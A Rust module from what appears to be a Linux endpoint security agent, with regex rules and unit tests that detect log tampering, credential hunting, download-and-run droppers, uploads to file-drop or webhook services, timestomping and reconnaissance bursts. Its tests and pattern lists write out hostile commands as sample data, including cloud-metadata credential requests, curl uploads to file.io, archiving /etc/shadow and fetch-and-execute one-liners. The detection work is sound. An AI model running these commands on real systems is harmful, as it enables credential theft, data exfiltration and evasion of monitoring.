//! Behaviour patterns at process start (agent 0.9.5, purple-team test 2026-12-01). Each check only looks at the
//! started program, its command line and its ancestry – nothing is blocked. New rules run in a trial phase on the
//! central server first (shadow) before they alert.
//!
//! - script started by an interpreter from a temporary folder (`sh /tmp/x.png`) – the execution guard only sees binaries
//! - switching off logging or security services (auditd, journald, firewall, fail2ban …)
//! - reading another process's memory via /proc/<pid>/mem
//! - hunting for credentials (cloud metadata credentials, key/credential files)
//! - discovering installed security software
//! - uploading files to paste/file-drop services or chat webhooks, ad-hoc web servers, browser databases
//! - a burst of discovery commands in one session (single commands are everyday admin work)

use std::collections::HashMap;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};

use regex::Regex;

use crate::proc::Info;

fn re(cell: &'static OnceLock<Regex>, pat: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(pat).unwrap())
}

fn base(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

const TMP: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/"];
const INTERPRETERS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "ash", "busybox", "perl", "ruby", "php", "node", "lua"];

fn interpreter(name: &str) -> bool {
    INTERPRETERS.contains(&name) || (name.starts_with("python") && name[6..].chars().all(|c| c.is_ascii_digit() || c == '.'))
        || (name.starts_with("php") && name[3..].chars().all(|c| c.is_ascii_digit() || c == '.'))
}

/// Script file an interpreter was started with, if it lies in a temporary folder. `cwd` resolves relative paths.
/// Excluded: well-known installer/automation work folders (apt, Ansible, Vagrant, cloud-init, mkinitramfs, systemd).
pub fn tmp_script(p: &Info, cwd: Option<&str>) -> Option<String> {
    let exe = base(&p.exe);
    if !interpreter(exe) && !interpreter(&p.comm) {
        return None;
    }
    let mut args = p.cmdline.split_whitespace().skip(1).peekable();
    // skip interpreter options (`-e`/`-c` run inline code – no script file)
    while let Some(a) = args.peek() {
        if *a == "-c" || *a == "-e" || *a == "-m" || *a == "-r" {
            return None;
        }
        if a.starts_with('-') {
            args.next();
            continue;
        }
        break;
    }
    let script = args.next()?;
    let full = if script.starts_with('/') {
        script.to_string()
    } else if let Some(d) = cwd.filter(|d| TMP.iter().any(|t| format!("{d}/").starts_with(t))) {
        format!("{}/{}", d.trim_end_matches('/'), script.trim_start_matches("./"))
    } else {
        return None;
    };
    if !TMP.iter().any(|t| full.starts_with(t)) {
        return None;
    }
    const WORK: &[&str] = &["/tmp/apt-", "/tmp/.ansible", "/tmp/ansible", "/tmp/vagrant", "/var/tmp/mkinitramfs", "/tmp/mkinitramfs", "/tmp/systemd-private-",
        "/tmp/cloud-init", "/var/tmp/cloud-init", "/tmp/tmp.", "/tmp/.mount_", "/tmp/snap-private-tmp/", "/tmp/dpkg-"];
    if WORK.iter().any(|w| full.starts_with(w)) {
        return None;
    }
    Some(full)
}

/// Switching off logging or a security service. Returns what was switched off.
pub fn impairment(cmd: &str) -> Option<&'static str> {
    static AUDIT: OnceLock<Regex> = OnceLock::new();
    static SVC: OnceLock<Regex> = OnceLock::new();
    static OTHER: OnceLock<Regex> = OnceLock::new();
    let c = cmd.trim();
    if re(&AUDIT, r"\bauditctl\s+(-D\b|-e\s*0\b)").is_match(c) {
        return Some("audit rules deleted or auditing switched off");
    }
    if re(&SVC, r"\b(systemctl|service)\s+(\S+\s+)*?(stop|disable|mask|kill)\s+(\S+\s+)*?(auditd|systemd-journald|rsyslog|syslog-ng|syslog|ufw|firewalld|nftables|netfilter-persistent|fail2ban|crowdsec|apparmor|clamav-daemon|clamd|tyrosecd|wazuh-agent|falco|osqueryd)(\.service)?\b")
        .is_match(c)
        || re(&OTHER, r"\bservice\s+(auditd|rsyslog|ufw|firewalld|fail2ban|apparmor|tyrosecd)\s+stop\b").is_match(c)
    {
        return Some("logging or security service stopped");
    }
    static FW: OnceLock<Regex> = OnceLock::new();
    if re(&FW, r"\bufw\s+disable\b|\b(ip6?tables)(\s+-w)?(\s+-t\s+filter)?\s+(-F|--flush)(\s+(INPUT|OUTPUT|FORWARD))?\s*$|\bnft\s+flush\s+ruleset\b|\bsetenforce\s+0\b|kernel\.randomize_va_space\s*=\s*0")
        .is_match(c)
    {
        return Some("firewall, SELinux or log retention switched off");
    }
    None
}

/// Firewall managers that flush and rebuild their own rules all the time (ufw reload, fail2ban bans, Docker networks)
pub fn firewall_manager(chain: &[String]) -> bool {
    const M: &[&str] = &["ufw", "fail2ban-server", "fail2ban-client", "firewalld", "firewall-cmd", "dockerd", "docker-proxy", "netfilter-persis",
        "iptables-restor", "iptables-apply", "csf", "lfd", "crowdsec-firewal", "cs-firewall-bou", "kube-proxy", "containerd", "libvirtd", "podman", "netavark"];
    chain.iter().skip(1).any(|c| M.contains(&c.as_str()))
}

/// Reading or writing another process's memory through /proc (credential dumping, code injection)
pub fn proc_mem(cmd: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    re(&R, r#"/proc/(\d+|\$\{?\w+\}?|"\$\{?\w+\}?")/mem\b"#).is_match(cmd)
}

/// Credential hunting: (severity, what)
pub fn credential_hunt(cmd: &str) -> Option<(&'static str, &'static str)> {
    static META: OnceLock<Regex> = OnceLock::new();
    static FIND: OnceLock<Regex> = OnceLock::new();
    if re(&META, r"169\.254\.169\.254/latest/(meta-data/iam/security-credentials|api/token)|metadata\.google\.internal/computeMetadata/v1/instance/service-accounts")
        .is_match(cmd)
    {
        return Some(("high", "cloud metadata credentials requested"));
    }
    // databases found by their file signature (SQLite header) – collecting local data stores
    if cmd.contains("SQLite format 3") {
        return Some(("medium", "search for database files by signature"));
    }
    if re(&FIND, r#"^(\S*/)?(find|locate|plocate|mlocate|grep|egrep|rg)\s.*(id_rsa|id_ed25519|id_ecdsa|id_dsa|\.aws/credentials|\.aws/\*|-path\s+['"]?\*/\.aws|credentials['"]?\s|\.kube/config|\.git-credentials|\.docker/config\.json|\.pgpass|\.my\.cnf|\.netrc|wallet\.dat|\*\.pem|\*\.key\b|\*\.kdbx|\*\.ppk)"#)
        .is_match(cmd)
    {
        return Some(("medium", "search for key or credential files"));
    }
    None
}

/// Download-and-run one-liner: a script interpreter fetches something from the network and executes it in the same
/// command (`python3 -c 'import requests … os.system(…)'`, perl LWP + system) – a classic dropper
pub fn download_exec(cmd: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    static NET: OnceLock<Regex> = OnceLock::new();
    static RUN: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    re(&R, r"(^|[\s/])(python[0-9.]*|perl|ruby|php[0-9.]*)\s+(-\S+\s+)*-(c|e|r)\s").is_match(&c)
        && re(&NET, r#"requests|urllib|urlopen|http\.client|httpx|lwp|net::http|open-uri|file_get_contents\(\s*['"]https?:|curl_exec"#).is_match(&c)
        && re(&RUN, r"os\.system|subprocess|os\.popen|\bexec\(|\bsystem\(|popen\(|chmod|shell_exec|passthru|`").is_match(&c)
}

/// Security software discovery: grep/ps/pgrep for at least two security products in one command
pub fn security_discovery(cmd: &str) -> bool {
    const PRODUCTS: &[&str] = &["falcon", "crowdstrike", "sentinel", "cbagent", "carbonblack", "cylance", "sophos", "eset", "kaspersky", "mdatp", "defender",
        "wazuh", "ossec", "osquery", "auditd", "sysmon", "tyrosec", "clamav", "clamd", "falco", "aide", "tripwire", "rkhunter", "chkrootkit", "elastic-agent",
        "filebeat", "auditbeat", "crowdsec", "fail2ban", "lynis", "qualys", "tanium", "trend", "bitdefender", "avast", "avg", "comodo", "imunify"];
    let c = cmd.to_ascii_lowercase();
    let first = base(c.split_whitespace().next().unwrap_or(""));
    let lister = matches!(first, "grep" | "egrep" | "pgrep" | "ps" | "pidof" | "systemctl" | "ls" | "find" | "dpkg" | "rpm")
        || c.contains("| grep") || c.contains("|grep") || c.contains("| egrep");
    lister && PRODUCTS.iter().filter(|p| c.contains(*p)).count() >= 2
}

/// Data leaving via upload services/webhooks, ad-hoc web servers, browser credential databases: (rule, severity, what)
pub fn exfil(cmd: &str) -> Option<(&'static str, &'static str, &'static str)> {
    static UP: OnceLock<Regex> = OnceLock::new();
    static SRV: OnceLock<Regex> = OnceLock::new();
    static BROWSER: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    let tool = c.contains("curl") || c.contains("wget") || c.contains("python") || c.contains("rclone");
    if tool
        && re(&UP, r"(discord(app)?\.com/api/webhooks/|api\.telegram\.org/bot|hooks\.slack\.com/services/|file\.io|transfer\.sh|0x0\.st|bashupload\.com|temp\.sh|oshi\.at|anonfiles|gofile\.io|pastebin\.com/api|paste\.ee|termbin\.com|webhook\.site|pipedream\.net|requestbin|ngrok-free\.app|filebin\.net|catbox\.moe)")
            .is_match(&c)
    {
        return Some(("exfil_upload", "high", "upload to a file-drop, paste or chat-webhook service"));
    }
    if re(&SRV, r"python[0-9.]*\s+(-\S+\s+)*-m\s+(http\.server|simplehttpserver|uploadserver)\b|\bphp[0-9.]*\s+-s\s+(0\.0\.0\.0|\[::\]|[a-z0-9.-]+):\d+|\bbusybox\s+httpd\b|\bruby\s+-run\s+-e\s*httpd")
        .is_match(&c)
    {
        return Some(("adhoc_webserver", "medium", "ad-hoc web server started (file sharing out of a folder)"));
    }
    if re(&BROWSER, r"(places\.sqlite|cookies\.sqlite|logins\.json|key[34]\.db|login data|/\.mozilla/firefox/|/\.config/(google-chrome|chromium)/)").is_match(&c)
        && !c.starts_with("firefox") && !c.contains("/firefox ") && !c.contains("chrome --")
    {
        return Some(("browser_data", "medium", "browser profile/credential database accessed"));
    }
    None
}

/// Timestomping: `touch` with an absolute date long ago or a reference file in a system folder (builds and installers
/// use relative times; installer ancestry is excluded by the caller)
pub fn timestomp(cmd: &str) -> Option<&'static str> {
    static OLD: OnceLock<Regex> = OnceLock::new();
    static REF: OnceLock<Regex> = OnceLock::new();
    static TOUCH: OnceLock<Regex> = OnceLock::new();
    let c = cmd.trim();
    if !re(&TOUCH, r"^(\S*/)?touch\s").is_match(c) {
        return None;
    }
    if re(&OLD, r#"\s-[acm]*(t\s*['"]?(19\d\d|200\d|201[0-4])|d\s*['"]?(19\d\d|200\d|201[0-4]|@0\b))|--date[= ]['"]?(19\d\d|200\d|201[0-4]|@0\b)"#).is_match(c) {
        return Some("file time set to a date long ago");
    }
    if re(&REF, r"\s(-r|--reference[= ])\s*/(bin|sbin|usr/bin|usr/sbin|etc|lib)/").is_match(c) {
        return Some("file time copied from a system file");
    }
    None
}

/// Secret files packed into an archive (tar/zip/gzip/7z or Python's archive modules): user database, SSH keys,
/// shell history, cloud credentials, web app configuration with database passwords
pub fn sensitive_archive(cmd: &str) -> bool {
    static PACK: OnceLock<Regex> = OnceLock::new();
    static SECRET: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    let packer = re(&PACK, r"^(\S*/)?(tar|zip|7z|7za|gzip|bzip2|xz|zstd|rar)\s|python[0-9.]*\s+(-\S+\s+)*-c\s.*\b(gzip|zipfile|tarfile|bz2|lzma)\b").is_match(&c);
    packer
        && re(&SECRET, r"(/etc/(passwd|shadow|sudoers|gshadow)\b|/\.ssh/(id_|authorized_keys)|\.bash_history|/\.aws/credentials|wp-config\.php|/\.env\b|\.git-credentials|\.pgpass|\.my\.cnf|/var/log/(wtmp|btmp|lastlog|auth\.log|secure|messages)\b|/var/(spool/)?mail/)")
            .is_match(&c)
}

/// `trap` one-liner that runs a payload when the shell exits or before every command
pub fn trap_payload(cmd: &str) -> bool {
    static TRAP: OnceLock<Regex> = OnceLock::new();
    static PAY: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    re(&TRAP, r"\btrap\s+.+\s+(exit|debug|err|sigterm|term|0)\b").is_match(&c)
        && re(&PAY, r"nohup|curl\s|wget\s|/dev/tcp/|\bnc\s|ncat|base64|/tmp/|/dev/shm/|/var/tmp/|\bpython[0-9.]*\s+-c|>>").is_match(&c)
}

/// Discovery command → a stable verb (`ps`, `read:/etc/passwd`, `ip-addr` …), None for everything else
pub fn recon_verb(cmd: &str) -> Option<String> {
    let mut it = cmd.split_whitespace();
    let prog = base(it.next()?);
    let args: Vec<&str> = it.collect();
    let has = |a: &str| args.iter().any(|x| *x == a || x.starts_with(a));
    const PLAIN: &[&str] = &["id", "whoami", "uname", "hostname", "hostnamectl", "w", "who", "last", "lastlog", "groups", "getent", "ifconfig", "netstat", "ss",
        "arp", "route", "lsmod", "dmidecode", "lscpu", "lsblk", "printenv", "env", "pgrep", "timedatectl", "locale", "lspci", "lsusb", "nproc", "users",
        "showmount", "smbclient", "nmcli", "resolvectl", "getcap", "virt-what", "systemd-detect-virt", "lshw", "hwinfo", "ps"];
    if PLAIN.contains(&prog) {
        // bare `env`/`printenv` with a command after them is a launcher, not discovery
        if matches!(prog, "env" | "printenv") && !args.is_empty() && !args[0].starts_with('-') {
            return None;
        }
        return Some(prog.to_string());
    }
    match prog {
        "ip" if args.first().is_some_and(|a| ["a", "addr", "address", "r", "route", "n", "neigh", "link", "l"].contains(a)) => Some(format!("ip-{}", args[0])),
        "systemctl" if has("list-") || has("--type") || has("--all") || has("status") && args.len() == 1 => Some("systemctl-list".into()),
        "service" if has("--status-all") => Some("service-list".into()),
        "crontab" if has("-l") => Some("crontab-l".into()),
        "sudo" if has("-l") && args.len() <= 2 => Some("sudo-l".into()),
        "lsof" if has("-i") => Some("lsof-i".into()),
        "find" if has("-perm") || has("-writable") || has("-user") || has("-uid") || has("-nouser") => Some("find-perm".into()),
        "cat" | "head" | "tail" | "less" | "more" | "grep" => {
            const FILES: &[&str] = &["/etc/passwd", "/etc/group", "/etc/shadow", "/etc/sudoers", "/etc/os-release", "/etc/lsb-release", "/etc/issue",
                "/etc/resolv.conf", "/etc/hosts", "/proc/version", "/proc/cpuinfo", "/proc/mounts", "/etc/fstab", "/etc/exports", "/etc/login.defs",
                "/etc/security/pwquality.conf", "/etc/pam.d/common-password", "/proc/net/tcp", "/proc/net/arp", "/etc/crontab", "/sys/class/dmi/id/product_name"];
            args.iter().find(|a| FILES.contains(a)).map(|f| format!("read:{f}"))
        }
        _ => None,
    }
}

/// Burst of discovery commands per session (the same verb counts once)
pub struct Recon {
    window: Duration,
    seen: HashMap<i64, Vec<(Instant, String)>>,
}

impl Recon {
    pub fn new(window: Duration) -> Self {
        Recon { window, seen: HashMap::new() }
    }

    /// Records a verb for a session; returns the distinct verbs if the threshold is reached
    pub fn note(&mut self, session: i64, verb: String, threshold: usize, now: Instant) -> Option<Vec<String>> {
        let w = self.window;
        self.seen.retain(|_, v| {
            v.retain(|(t, _)| now.duration_since(*t) < w);
            !v.is_empty()
        });
        let v = self.seen.entry(session).or_default();
        if !v.iter().any(|(_, x)| *x == verb) {
            v.push((now, verb));
        }
        if v.len() >= threshold {
            let out = v.iter().map(|(_, x)| x.clone()).collect();
            v.clear(); // report once per burst
            return Some(out);
        }
        None
    }
}

/// Session id of a process (falls back to the parent while the process is already gone)
pub fn session(pid: u32, ppid: u32) -> i64 {
    // SAFETY: getsid only reads kernel state for the given pid
    let s = unsafe { libc::getsid(pid as libc::pid_t) };
    if s > 0 {
        return s as i64;
    }
    let s = unsafe { libc::getsid(ppid as libc::pid_t) };
    if s > 0 {
        s as i64
    } else {
        -(ppid as i64)
    }
}

/// Programs whose discovery commands are routine (login banner, monitoring, configuration management)
pub fn routine_recon(chain: &[String]) -> bool {
    const ROUTINE: &[&str] = &["50-landscape-sy", "landscape-sysin", "update-motd", "run-parts", "zabbix_agentd", "zabbix_agent2", "telegraf", "node_exporter",
        "netdata", "nagios", "nrpe", "check_mk_agent", "datadog-agent", "newrelic-infra", "facter", "puppet", "salt-minion", "chef-client", "collectd",
        "munin-node", "icinga2", "sosreport", "needrestart", "unattended-upgr", "apt-check", "landscape-clien", "cloud-init", "tyrosecd", "plesk", "sw-engine",
        "cpanel", "whmapi1", "imunify-agent", "lfd", "csf"];
    chain.iter().skip(1).any(|c| ROUTINE.contains(&c.as_str()) || c.starts_with("check_"))
}

static RECON: OnceLock<Mutex<Recon>> = OnceLock::new();

/// Notes a discovery command; returns the verbs once a burst is reached (web context: 2, otherwise 6 in 2 min)
pub fn recon_burst(p: &Info, chain: &[String], web: bool) -> Option<Vec<String>> {
    let verb = recon_verb(&p.cmdline).or_else(|| recon_verb(&format!("{} {}", p.comm, p.cmdline.split_once(' ').map(|x| x.1).unwrap_or(""))))?;
    if routine_recon(chain) {
        return None;
    }
    let sid = session(p.pid, p.ppid);
    let r = RECON.get_or_init(|| Mutex::new(Recon::new(Duration::from_secs(120))));
    let mut g = r.lock().ok()?;
    g.note(if web { -1_000_000 - sid } else { sid }, verb, if web { 2 } else { 6 }, Instant::now())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn info(comm: &str, exe: &str, cmdline: &str) -> Info {
        Info { pid: 999_999, ppid: 1, comm: comm.into(), exe: exe.into(), cmdline: cmdline.into(), gone: true }
    }

    #[test]
    fn scripts_from_tmp() {
        assert_eq!(tmp_script(&info("sh", "/usr/bin/dash", "sh /tmp/image.png"), None).as_deref(), Some("/tmp/image.png"));
        assert_eq!(tmp_script(&info("bash", "/usr/bin/bash", "bash -x /dev/shm/.a"), None).as_deref(), Some("/dev/shm/.a"));
        assert_eq!(tmp_script(&info("python3", "/usr/bin/python3.12", "python3 run.py"), Some("/var/tmp/x")).as_deref(), Some("/var/tmp/x/run.py"));
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash -c /tmp/x"), None).is_none(), "inline code is checked elsewhere");
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash /usr/local/bin/backup.sh"), None).is_none());
        assert!(tmp_script(&info("sh", "/usr/bin/dash", "sh /tmp/apt-dpkg-install-x/postinst"), None).is_none());
        assert!(tmp_script(&info("python3", "/usr/bin/python3", "python3 /tmp/.ansible-root/tmp/AnsiballZ_setup.py"), None).is_none());
        assert!(tmp_script(&info("curl", "/usr/bin/curl", "curl /tmp/x"), None).is_none(), "not an interpreter");
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash run.sh"), Some("/root")).is_none());
    }

    #[test]
    fn impairments() {
        for c in ["auditctl -D", "auditctl -e 0", "systemctl stop auditd", "systemctl disable --now fail2ban.service", "systemctl mask systemd-journald",
            "service rsyslog stop", "ufw disable", "iptables -F", "iptables -F INPUT", "nft flush ruleset", "setenforce 0", "sysctl -w kernel.randomize_va_space=0"] {
            assert!(impairment(c).is_some(), "{c}");
        }
        for c in ["auditctl -l", "systemctl restart rsyslog", "systemctl status auditd", "ufw allow 22/tcp", "iptables -L", "systemctl stop nginx", "journalctl -u ssh", "journalctl --vacuum-time=7d",
            "iptables -F ufw-before-input", "iptables -w -F f2b-sshd", "iptables -t nat -F DOCKER"] {
            assert!(impairment(c).is_none(), "{c}");
        }
    }

    #[test]
    fn memory_and_credentials() {
        assert!(proc_mem("dd if=/proc/1234/mem of=/tmp/x bs=1 skip=1 count=2"));
        assert!(proc_mem("dd if=/proc/\"${PID}\"/mem of=/tmp/out"));
        assert!(!proc_mem("cat /proc/meminfo") && !proc_mem("cat /proc/1/maps"));
        assert_eq!(credential_hunt("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/").map(|x| x.0), Some("high"));
        assert_eq!(credential_hunt("find / -name id_rsa -type f").map(|x| x.0), Some("medium"));
        assert_eq!(credential_hunt("find / -name credentials -type f -path */.aws/*").map(|x| x.0), Some("medium"));
        assert!(credential_hunt("find /var/www -name '*.php' -mtime -1").is_none());
        assert!(credential_hunt("curl http://169.254.169.254/latest/meta-data/instance-id").is_none(), "instance id is harmless");
    }

    #[test]
    fn discovery_and_exfil() {
        assert!(security_discovery("ps aux | grep -E falcon|sentinel|wazuh"));
        assert!(security_discovery("pgrep -f auditd|osquery"));
        assert!(!security_discovery("systemctl status fail2ban"));
        assert!(!security_discovery("grep wazuh /etc/hosts"));
        assert_eq!(exfil("curl -F file=@/tmp/a.tgz https://file.io").map(|x| x.0), Some("exfil_upload"));
        assert_eq!(exfil("curl -H x -d @/tmp/d https://discord.com/api/webhooks/1/abc").map(|x| x.0), Some("exfil_upload"));
        assert_eq!(exfil("python3 -m http.server 9090").map(|x| x.0), Some("adhoc_webserver"));
        assert_eq!(exfil("php -S 0.0.0.0:8080").map(|x| x.0), Some("adhoc_webserver"));
        assert_eq!(exfil("find / -name places.sqlite").map(|x| x.0), Some("browser_data"));
        assert!(exfil("curl -fsSL https://get.tyrosec.com/install.sh").is_none());
        assert!(exfil("php artisan serve").is_none());
    }

    #[test]
    fn timestomp_archive_trap() {
        assert!(timestomp("touch -a -t 197001010000.00 /tmp/x").is_some());
        assert!(timestomp("touch -d @0 /var/www/html/index.php").is_some());
        assert!(timestomp("touch -r /bin/ls /tmp/.x").is_some());
        assert!(timestomp("touch -d '2 hours ago' /tmp/stamp").is_none() && timestomp("touch /tmp/x").is_none() && timestomp("touch -t 202512010000 x").is_none());
        assert!(sensitive_archive("tar czf /tmp/a.tgz /etc/passwd /etc/shadow"));
        assert!(sensitive_archive("python3 -c import gzip; gzip.open('/tmp/x.gz','wb').write(open('/root/.bash_history','rb').read())"));
        assert!(!sensitive_archive("tar czf /backup/www.tgz /var/www/html") && !sensitive_archive("gzip -9 access.log"));
        assert!(sensitive_archive("zip /tmp/x.zip /var/log/wtmp /var/log/btmp"));
        assert!(download_exec("python3 -c import requests;import os;s=requests.session();os.system('sh x.sh')"));
        assert!(download_exec("perl -e use LWP::Simple; getstore('http://x/y','/tmp/y'); system('/tmp/y')"));
        assert!(!download_exec("python3 -c import requests; print(requests.get('https://x').status_code)"), "download only");
        assert!(!download_exec("python3 manage.py migrate"));
        assert_eq!(credential_hunt("bash -c if [[ \"$(head -c 15 x | strings)\" == \"SQLite format 3\" ]]; then echo x; fi").map(|x| x.0), Some("medium"));
        assert!(trap_payload("bash -c trap 'nohup sh /tmp/x &' EXIT"));
        assert!(trap_payload("sh -c trap \"echo x >> /tmp/log\" DEBUG"));
        assert!(!trap_payload("bash -c trap 'rm -f $tmpfile' EXIT") && !trap_payload("trap cleanup EXIT"));
    }

    #[test]
    fn recon_verbs_and_burst() {
        assert_eq!(recon_verb("uname -a").as_deref(), Some("uname"));
        assert_eq!(recon_verb("/usr/bin/cat /etc/passwd").as_deref(), Some("read:/etc/passwd"));
        assert_eq!(recon_verb("ip a").as_deref(), Some("ip-a"));
        assert_eq!(recon_verb("systemctl --type=service").as_deref(), Some("systemctl-list"));
        assert!(recon_verb("env FOO=1 make").is_none() && recon_verb("cat /var/log/syslog").is_none() && recon_verb("ls -la").is_none());
        let mut r = Recon::new(Duration::from_secs(120));
        let t = Instant::now();
        for v in ["id", "uname", "id", "ps", "ss", "w"] {
            assert!(r.note(7, v.into(), 6, t).is_none(), "duplicates count once");
        }
        assert_eq!(r.note(7, "read:/etc/passwd".into(), 6, t).map(|v| v.len()), Some(6));
        assert!(r.note(7, "lsmod".into(), 6, t).is_none(), "reset after a report");
        // old entries fall out of the window; sessions are separate
        let mut r = Recon::new(Duration::from_secs(120));
        for v in ["id", "uname", "ps", "ss", "w"] {
            r.note(1, v.into(), 6, t);
        }
        assert!(r.note(2, "lsmod".into(), 6, t).is_none());
        assert!(r.note(1, "lsmod".into(), 6, t + Duration::from_secs(200)).is_none());
        assert!(routine_recon(&["uname".into(), "50-landscape-sy".into()]) && !routine_recon(&["uname".into(), "bash".into()]));
    }
}
